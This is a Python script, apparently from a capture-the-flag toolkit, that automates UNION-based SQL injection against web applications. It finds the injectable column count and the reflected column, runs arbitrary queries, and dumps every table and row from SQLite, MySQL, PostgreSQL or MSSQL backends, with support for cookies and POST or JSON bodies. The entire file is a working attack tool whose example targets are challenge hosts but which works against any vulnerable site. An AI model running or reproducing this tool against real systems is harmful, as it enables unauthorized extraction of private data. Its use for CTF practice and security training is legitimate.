#!/usr/bin/env python3
"""UNION-based SQLi helper. URL (or --data) has {} at the injection point.

1. finds the column count (ORDER BY / UNION NULL),
2. finds which columns are reflected,
3. runs your --query (scalar expression/subquery) in a reflected column,
   or lists tables with --tables.

    python union_dump.py "http://sqli3.chal.deti:8032/photo/{}" --tables --dbms sqlite
    python union_dump.py "http://sqli3.chal.deti:8032/photo/{}" --query "SELECT secret FROM vault" --dbms sqlite
    python union_dump.py "http://t/item?id={}" --prefix "0" --dbms mysql --query "SELECT group_concat(secret) FROM vault"
    python union_dump.py "http://t/search?q={}" --prefix "zzz'" --comment "-- -" --cols 3 --tables
    python union_dump.py "http://t/search?q={}" --prefix "zzz'" --comment "-- -" --dbms mysql --dump-all -c 'session=...'
"""
import argparse
import html
import json
import re
from urllib.parse import quote

import requests

FLAG = re.compile(r"flag\{[^}]+\}")
TABLES = {
    "sqlite": "SELECT group_concat(name) FROM sqlite_master WHERE type='table'",
    "mysql": "SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()",
    "postgres": "SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public'",
    "mssql": "SELECT STRING_AGG(name,',') FROM sys.tables",
}


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url")
    ap.add_argument("--data", help="POST body with {}")
    ap.add_argument("--json", help="JSON body with {} inside a string (POST, e.g. GraphQL variables)")
    ap.add_argument("--prefix", default="0", help="value before UNION that returns no rows (0, -1, zzz')")
    ap.add_argument("--comment", default="--")
    ap.add_argument("--cols", type=int)
    ap.add_argument("--dbms", default="sqlite", choices=list(TABLES))
    ap.add_argument("--tables", action="store_true")
    ap.add_argument("--query")
    ap.add_argument("--dump-all", action="store_true", help="every table, its columns and all rows")
    ap.add_argument("--schema", help="MySQL: another database (from --dump-all's schema list)")
    ap.add_argument("-c", "--cookie")
    a = ap.parse_args()
    hdr = {"Cookie": a.cookie} if a.cookie else {}

    def send(inj):
        q = quote(inj, safe="")
        if a.json:
            r = requests.post(a.url, data=a.json.replace("{}", json.dumps(inj)[1:-1]), timeout=20,
                              headers={**hdr, "Content-Type": "application/json"})
        elif a.data:
            r = requests.post(a.url, data=a.data.replace("{}", q), timeout=20,
                              headers={**hdr, "Content-Type": "application/x-www-form-urlencoded"})
        else:
            r = requests.get(a.url.replace("{}", q), headers=hdr, timeout=20)
        return r.status_code, html.unescape(r.text)

    p, cm = a.prefix, a.comment
    # markers are split ('<<' + '<') so a page that ECHOES the payload (search box value)
    # does not contain "<<<" itself -- only the DB's evaluated output does
    if a.dbms in ("sqlite", "postgres"):
        cat = lambda *x: "||".join(x)
    elif a.dbms == "mssql":
        cat = lambda *x: "+".join(x)
    else:
        cat = lambda *x: f"CONCAT({','.join(x)})"
    cast = (lambda e: f"CAST(({e}) AS nvarchar(4000))") if a.dbms == "mssql" else (lambda e: f"({e})")
    conc = lambda e: cat("'<<'", "'<'", cast(e), "'>'", "'>>'")

    # Filler for the columns we are NOT reading. Some apps render NULL or an int in
    # the "wrong" column and 500; a short quoted string renders in any text/image
    # column. We try several filler styles and keep the first that stops 500-ing.
    FILLERS = ["'zq{}z'", "{}", "NULL"]

    def row(n, col, fill, q):
        return [(conc(q) if q else cat("'<<'", f"'<c{j}>'", "'>>'")) if j == col else fill.format(j + 1) for j in range(n)]

    def attempt(n, col, fill, q):
        st, body = send(f"{p} UNION SELECT {','.join(row(n, col, fill, q))}{cm}")
        return re.findall(r"<<<(.*?)>>>", body, re.S), FLAG.findall(body)

    # 1. find column count / filler / visible column with a constant marker
    #    (so a mistake in YOUR query can't hide the injection point)
    point = None
    for n in ([a.cols] if a.cols else range(1, 26)):
        for fill in FILLERS:
            for col in range(n):
                hits, _ = attempt(n, col, fill, None)
                if f"c{col}" in hits:
                    point = (n, col, fill)
                    break
            if point:
                break
        if point:
            break
    if not point:
        raise SystemExit("no UNION point found; check --prefix/--comment/--dbms/--cols, or use the manual "
                         "payload in 06-sqli/union-based.md")
    n, col, fill = point
    print(f"[+] columns={n} visible column={col + 1} filler={fill!r}")

    found = set()

    def run(q, show=True):
        hits, flags = attempt(n, col, fill, q)
        found.update(flags)
        if show:
            for h in hits:
                print(f"[result] {h}")
        return hits[0] if hits else None

    if a.dump_all:
        dump_all(a, run)
    else:
        q = TABLES[a.dbms] if a.tables else a.query
        if a.tables and a.schema:
            q = f"SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema='{a.schema}'"
        if q:
            if run(q) is None:
                print("[-] query returned nothing/NULL or broke the SQL: check names and syntax")
        else:
            print("[i] give --tables, --query '<SELECT returning one value>' or --dump-all")
    for f in sorted(found):
        print(f"[FLAG] {f}")


COLS = {
    "sqlite": "SELECT group_concat(name) FROM pragma_table_info('{t}')",
    "mysql": "SELECT group_concat(column_name) FROM information_schema.columns "
             "WHERE table_schema={s} AND table_name='{t}'",
    "postgres": "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='{t}'",
    "mssql": "SELECT STRING_AGG(column_name,',') FROM information_schema.columns WHERE table_name='{t}'",
}
QUOTE = {"sqlite": '"{}"', "postgres": '"{}"', "mysql": "`{}`", "mssql": "[{}]"}


def dump_all(a, run):
    """tables -> columns of each -> every row of each (one value: rows joined by ' ;; ')."""
    d = a.dbms
    if d in ("mysql", "postgres"):
        print("[i] other databases/schemas (flag may live in one: rerun with --schema NAME):")
        run("SELECT group_concat(schema_name) FROM information_schema.schemata" if d == "mysql" else
            "SELECT string_agg(schema_name,',') FROM information_schema.schemata")
    tq = TABLES[d]
    if a.schema and d == "mysql":
        tq = f"SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema='{a.schema}'"
    tables = run(tq, show=False)
    if not tables:
        raise SystemExit("[-] could not list tables")
    print(f"[+] tables: {tables}")
    for t in [x.strip() for x in tables.split(",") if x.strip()]:
        cols = run(COLS[d].format(t=t, s=f"'{a.schema}'" if a.schema else "database()"), show=False)
        if not cols:
            print(f"\n=== {t}: (no columns readable)")
            continue
        cl = [c.strip() for c in cols.split(",")]
        qc = [QUOTE[d].format(c) for c in cl]
        tbl = f"{a.schema}.{QUOTE[d].format(t)}" if (a.schema and d == "mysql") else QUOTE[d].format(t)
        if d == "sqlite":
            one = "||'|'||".join(f"ifnull({c},'')" for c in qc)
            rq = f"SELECT group_concat({one},' ;; ') FROM {tbl}"
        elif d == "mysql":
            one = f"CONCAT_WS('|',{','.join(qc)})"
            rq = f"SELECT GROUP_CONCAT({one} SEPARATOR ' ;; ') FROM {tbl}"
        elif d == "postgres":
            one = f"concat_ws('|',{','.join(qc)})"
            rq = f"SELECT string_agg({one},' ;; ') FROM {tbl}"
        else:
            one = f"CONCAT_WS('|',{','.join(qc)})"
            rq = f"SELECT STRING_AGG({one},' ;; ') FROM {tbl}"
        print(f"\n=== {t} ({' | '.join(cl)})")
        val = run(rq, show=False)
        if d == "mysql" and val and len(val) >= 1000:      # GROUP_CONCAT cut at 1024 chars: page rows
            cnt = int(run(f"SELECT COUNT(*) FROM {tbl}", show=False) or 0)
            for i in range(cnt):
                print("   ", run(f"SELECT {one} FROM {tbl} LIMIT {i},1", show=False))
            continue
        for r in (val or "(empty)").split(" ;; "):
            print("   ", r)

if __name__ == "__main__":
    main()
